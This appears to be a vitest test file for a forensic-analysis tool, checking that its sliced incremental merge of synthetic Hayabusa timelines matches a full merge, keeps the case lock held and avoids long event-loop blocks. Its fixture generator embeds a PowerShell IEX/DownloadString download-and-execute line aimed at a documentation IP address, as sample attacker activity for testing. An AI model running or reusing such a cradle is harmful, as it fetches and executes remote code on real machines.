import { describe, it, expect, beforeEach, afterEach } from "vitest";
import { mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { monitorEventLoopDelay } from "node:perf_hooks";
import { CaseStore } from "../../src/storage/caseStore.js";
import { StateStore } from "../../src/analysis/stateStore.js";
import { StateLock } from "../../src/analysis/stateLock.js";
import { deltaSchema, type AnalysisDelta } from "../../src/analysis/responseSchema.js";
import { mergeDelta, type WindowContext } from "../../src/analysis/stateMerge.js";
import { mergeIntoCase, mergeIndexStamp } from "../../src/analysis/caseMerge.js";
import { mergeIncrementally } from "../../src/analysis/incrementalMerge.js";
import { parseHayabusaTimeline } from "../../src/analysis/hayabusaImport.js";
import { deltaIocs } from "../../src/analysis/ingest/importState.js";

// #3964: the incremental importer merge hands the event loop a turn between slices of its per-row
// steps and between its whole-batch passes. The merged case must be exactly what it was before —
// sliced after every row (budget 0), never sliced (Infinity) and the full merge all store the same
// bytes — and the turns must never let another writer of the case in.
//
// Every value is synthetic: documentation hosts (.lab.example), RFC 5737 / RFC 1918 addresses.

const LEVELS = ["informational", "low", "medium", "high", "critical"];

/** A seeded mixed Hayabusa JSONL timeline: logons, process starts, script blocks, service installs. */
function hayabusa(first: number, n: number, spread = 1): string {
  const lines: string[] = [];
  for (let i = first; i < first + n; i++) {
    const kind = i % 4;
    const details =
      kind === 0
        ? { Type: 3, TgtUser: `user${i % 41}`, SrcComp: `WS${i % 13}`, SrcIP: `10.0.${i % 7}.${i % 200}` }
        : kind === 1
          ? {
              Cmdline: `C:\\Windows\\Temp\\t${i % 90}.exe -a ${Math.floor(i / spread) % 1e6}`,
              Proc: `C:\\Windows\\Temp\\t${i % 90}.exe`,
              User: `user${i % 41}`,
              ParentCmdline: "C:\\Windows\\explorer.exe",
              PID: 1000 + i,
              Hashes: `SHA256=${(i % 70).toString(16).padStart(64, "a")}`,
            }
          : kind === 2
            ? {
                ScriptBlock: `IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.${i % 50}/p${Math.floor(i / spread)}')`,
              }
            : { Svc: `svc${i % 30}`, Path: `C:\\Windows\\Temp\\svc${i % 30}.exe`, Account: "LocalSystem" };
    lines.push(
      JSON.stringify({
        Timestamp: `2026-07-${String(1 + (i % 27)).padStart(2, "0")} 1${i % 10}:${String(i % 60).padStart(2, "0")}:0${i % 7}.000 +00:00`,
        Computer: `WKS-${i % 9}.lab.example`,
        Channel: ["Sec", "Sysmon", "PwSh", "Sys"][kind],
        EventID: [4624, 1, 4104, 7045][kind],
        RecordID: 5000 + i,
        Level: LEVELS[(i * 13) % 5],
        RuleTitle: [`Logon Type ${i % 5}`, `Proc Exec ${i % 11}`, `Susp PS ${i % 7}`, `Svc Install ${i % 3}`][
          kind
        ],
        Details: details,
      }),
    );
  }
  return lines.join("\n");
}

function delta(prefix: string, first: number, n: number, spread = 1e9): AnalysisDelta {
  // A finite spread makes every row distinct and keeps each one (no aggregation), so the merge holds them all.
  const parsed = parseHayabusaTimeline(hayabusa(first, n, spread), spread < 1e9 ? { aggregate: false } : {});
  return deltaSchema.parse({
    findings: [],
    iocs: deltaIocs(parsed.iocs, prefix),
    mitreTechniques: [],
    forensicEvents: parsed.events.map((e, i) => ({ ...e, id: `${prefix}e${i + 1}`, sources: ["Hayabusa"] })),
    threadsOpened: [],
    threadsClosed: [],
    timelineNote: `Hayabusa import: ${parsed.events.length} event(s)`,
    summary: "",
  });
}

let root: string;
let store: StateStore;
let step = 0;
const CASES = ["full", "sliced", "whole"] as const;

beforeEach(async () => {
  root = await mkdtemp(join(tmpdir(), "dfir-incmerge-yield-"));
  const cases = new CaseStore(root);
  for (const caseId of CASES)
    await cases.createCase({ caseId, name: caseId, investigator: "i", aiProvider: null });
  store = new StateStore(cases);
  step = 0;
});

afterEach(async () => {
  await rm(root, { recursive: true, force: true });
});

function windowCtx(): WindowContext {
  step++;
  return {
    windowSequence: -1,
    timestamp: `2026-09-30T10:${String(step).padStart(2, "0")}:00.000Z`,
    sourceScreenshots: [`hayabusa-${step}.jsonl`],
  };
}

/** The first import through the full merge, which indexes each case for the incremental one. */
async function seed(d: AnalysisDelta): Promise<WindowContext> {
  const ctx = windowCtx();
  await store.save(mergeDelta(await store.load("full"), d, ctx));
  for (const c of ["sliced", "whole"]) await mergeIntoCase(store, c, d, ctx, (s) => mergeDelta(s, d, ctx));
  return ctx;
}

const bytes = async (caseId: string) => JSON.stringify({ ...(await store.load(caseId)), caseId: "x" });

describe("incremental merge in slices (#3964)", () => {
  it("stores the same bytes sliced after every row, never sliced, and through the full merge", async () => {
    await seed(delta("h1", 0, 400));
    const imports: [string, number, number][] = [
      ["h2", 400, 400],
      ["h3", 200, 400], // half of it overlaps h2's records: held rows, revisions, correlation
      ["h4", 0, 400], // a re-import of the seed
    ];
    for (const [prefix, first, n] of imports) {
      const d = delta(prefix, first, n);
      const ctx = windowCtx();
      await store.save(mergeDelta(await store.load("full"), d, ctx));
      const sliced = await mergeIncrementally(store, "sliced", d, ctx, mergeIndexStamp(), 0);
      const whole = await mergeIncrementally(store, "whole", d, ctx, mergeIndexStamp(), Infinity);
      expect(sliced.ok, JSON.stringify(sliced)).toBe(true); // the fast path ran, not a fallback
      expect(whole.ok).toBe(true);
      if (!sliced.ok || !whole.ok) return;
      expect(sliced.read).toBe(whole.read);
      expect(sliced.written).toBe(whole.written);
      expect(JSON.stringify({ ...sliced.state, caseId: "x" })).toBe(
        JSON.stringify({ ...whole.state, caseId: "x" }),
      );
      const full = await bytes("full");
      expect(await bytes("sliced")).toBe(full);
      expect(await bytes("whole")).toBe(full);
    }
  }, 60_000);

  it("keeps the case's state lock across its turns: a second writer waits for the whole merge", async () => {
    await seed(delta("h1", 0, 300));
    const lock = new StateLock();
    const d = delta("h2", 300, 300);
    const ctx = windowCtx();
    const order: string[] = [];
    let turns = 0;
    let turning = true;
    const spin = () => {
      turns++;
      if (turning) setImmediate(spin);
    };
    setImmediate(spin);
    const merge = lock.runExclusive("sliced", async () => {
      order.push("merge:start");
      const out = await mergeIncrementally(store, "sliced", d, ctx, mergeIndexStamp(), 0);
      order.push("merge:end");
      return out;
    });
    const writer = lock.runExclusive("sliced", async () => {
      order.push(`writer (turns so far ${turns > 10 ? "many" : "few"})`);
    });
    const [out] = await Promise.all([merge, writer]);
    turning = false;
    expect(out.ok).toBe(true);
    expect(turns).toBeGreaterThan(10); // the merge did hand the loop turns
    expect(order).toEqual(["merge:start", "merge:end", "writer (turns so far many)"]);
    // and the result is the one a merge with no turns stores
    await mergeIncrementally(store, "whole", d, ctx, mergeIndexStamp(), Infinity);
    expect(await bytes("sliced")).toBe(await bytes("whole"));
  });

  it("never blocks the event loop for the length of a whole merge", async () => {
    await seed(delta("h1", 0, 2000, 1));
    const d = delta("h2", 2000, 6000, 1); // distinct rows: few fold, so the merge holds thousands
    const ctx = windowCtx();
    const h = monitorEventLoopDelay({ resolution: 5 });
    h.enable();
    const t0 = performance.now();
    const out = await mergeIncrementally(store, "sliced", d, ctx, mergeIndexStamp());
    const wall = performance.now() - t0;
    h.disable();
    expect(out.ok).toBe(true);
    const maxBlockMs = h.max / 1e6;
    // A share of the merge's own wall time, so a slower CI host scales both sides: before #3964 one
    // block held the loop for about 19% of it here, sliced the longest (one whole-batch pass) about 5%.
    console.log(
      `[3964] merge ${wall.toFixed(0)} ms over ${d.forensicEvents?.length} rows, longest block ${maxBlockMs.toFixed(0)} ms`,
    );
    expect(maxBlockMs).toBeLessThan(wall * 0.1);
  }, 60_000);
});
